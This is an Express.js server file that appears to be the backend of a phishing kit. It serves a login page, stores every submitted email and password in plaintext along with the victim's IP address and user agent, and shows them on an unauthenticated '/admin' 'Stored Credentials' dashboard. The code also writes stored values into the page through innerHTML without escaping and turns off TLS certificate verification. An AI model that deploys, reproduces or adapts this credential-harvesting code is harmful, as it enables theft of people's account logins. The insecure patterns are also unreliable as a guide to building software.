const express = require('express');
const { Pool } = require('pg');
const cors = require('cors');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

// Middleware
app.use(cors());
app.use(express.json());
app.use(express.static('public')); // Serve static files

// PostgreSQL connection (Supabase / Render Postgres)
const pool = new Pool({
  connectionString: process.env.DATABASE_URL,
  ssl: { rejectUnauthorized: false }
});

// Ensure table exists
(async () => {
  try {
    await pool.query(`
      CREATE TABLE IF NOT EXISTS user_credentials (
        id SERIAL PRIMARY KEY,
        email TEXT NOT NULL,
        password TEXT NOT NULL,
        ip_address TEXT,
        user_agent TEXT,
        timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP
      )
    `);
    console.log("✅ user_credentials table is ready");
  } catch (err) {
    console.error("❌ Error creating table:", err.message);
  }
})();

// Route to handle credential submission
app.post('/api/credentials', async (req, res) => {
  const { email, password } = req.body;

  if (!email || !password) {
    return res.status(400).json({
      success: false,
      message: 'Email and password are required'
    });
  }

  const ipAddress = req.ip;
  const userAgent = req.get('User-Agent');

  try {
    const result = await pool.query(
      `INSERT INTO user_credentials (email, password, ip_address, user_agent) 
       VALUES ($1, $2, $3, $4) RETURNING id`,
      [email, password, ipAddress, userAgent]
    );

    console.log(`✅ New entry: ID ${result.rows[0].id}, Email: ${email}`);
    res.json({
      success: true,
      message: 'Credentials stored successfully',
      id: result.rows[0].id
    });
  } catch (err) {
    console.error("❌ Database error:", err.message);
    res.status(500).json({
      success: false,
      message: 'Database error'
    });
  }
});

// Route to view all stored credentials
app.get('/api/credentials', async (req, res) => {
  try {
    const result = await pool.query(`
      SELECT id, email, password, ip_address, user_agent, timestamp
      FROM user_credentials
      ORDER BY timestamp DESC
    `);

    res.json({
      success: true,
      data: result.rows
    });
  } catch (err) {
    console.error("❌ Database error:", err.message);
    res.status(500).json({
      success: false,
      message: 'Database error'
    });
  }
});

// Admin dashboard
app.get('/admin', (req, res) => {
  res.send(`
    <!DOCTYPE html>
    <html>
    <head>
      <title>Admin Dashboard</title>
      <style>
        body { font-family: Arial, sans-serif; padding: 20px; }
        table { border-collapse: collapse; width: 100%; }
        th, td { border: 1px solid #ddd; padding: 8px; text-align: left; }
        th { background-color: #f2f2f2; }
        .refresh-btn { padding: 10px 20px; margin-bottom: 20px; }
      </style>
    </head>
    <body>
      <h1>Stored Credentials</h1>
      <button class="refresh-btn" onclick="loadCredentials()">Refresh</button>
      <div id="credentials-table"></div>

      <script>
        async function loadCredentials() {
          try {
            const response = await fetch('/api/credentials');
            const result = await response.json();

            if (result.success) {
              let tableHTML = \`
                <table>
                  <tr>
                    <th>ID</th>
                    <th>Email</th>
                    <th>Password</th>
                    <th>IP Address</th>
                    <th>User Agent</th>
                    <th>Timestamp</th>
                  </tr>
              \`;

              result.data.forEach(row => {
                tableHTML += \`
                  <tr>
                    <td>\${row.id}</td>
                    <td>\${row.email}</td>
                    <td>\${row.password}</td>
                    <td>\${row.ip_address}</td>
                    <td>\${row.user_agent}</td>
                    <td>\${row.timestamp}</td>
                  </tr>
                \`;
              });

              tableHTML += '</table>';
              document.getElementById('credentials-table').innerHTML = tableHTML;
            }
          } catch (error) {
            console.error('Error loading credentials:', error);
          }
        }

        loadCredentials();
      </script>
    </body>
    </html>
  `);
});

// Serve login page
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// Error handling
app.use((err, req, res, next) => {
  console.error("❌ Unexpected error:", err.stack);
  res.status(500).json({
    success: false,
    message: 'Something went wrong!'
  });
});

// Start server
app.listen(PORT, () => {
  console.log(`🚀 Server running on http://localhost:${PORT}`);
  console.log(`🔑 Admin dashboard: http://localhost:${PORT}/admin`);
});
